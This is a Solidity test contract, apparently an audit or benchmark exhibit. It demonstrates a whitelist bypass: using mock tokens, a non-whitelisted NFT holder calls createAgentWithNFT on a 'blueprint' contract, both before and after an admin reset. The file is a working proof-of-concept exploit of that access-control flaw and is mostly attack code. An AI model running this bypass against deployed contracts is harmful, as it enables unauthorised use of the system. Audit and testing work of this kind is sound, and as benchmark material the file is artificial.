// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_485_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xB0B);
        uint256 tokenId = 1;
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, tokenId);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 p1 = bytes32(uint256(0x1001));
        bytes32 p2 = bytes32(uint256(0x1002));

        // First bypass: non-whitelisted NFT holder creates agent via createAgentWithNFT.
        vm.prank(attacker);
        blueprint.createAgentWithNFT(p1, "proposal1", address(0), "url1", tokenId);
        assertEq(uint8(blueprint.nftTokenIdMap(tokenId)), 2, "first bypass failed");

        // Admin resets status, then removes whitelist to restore non-whitelisted state.
        blueprint.resetAgentCreationStatus(attacker, tokenId);
        blueprint.deleteWhitelistAddress(attacker);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should be non-whitelisted");
        assertEq(uint8(blueprint.nftTokenIdMap(tokenId)), 0, "tokenId not reset");

        // Second bypass after reset.
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            p2,
            "proposal2",
            address(0),
            "url2",
            tokenId
        );
        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should remain non-whitelisted");
        assertEq(uint8(blueprint.nftTokenIdMap(tokenId)), 2, "second bypass did not mark token used");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
    }
}
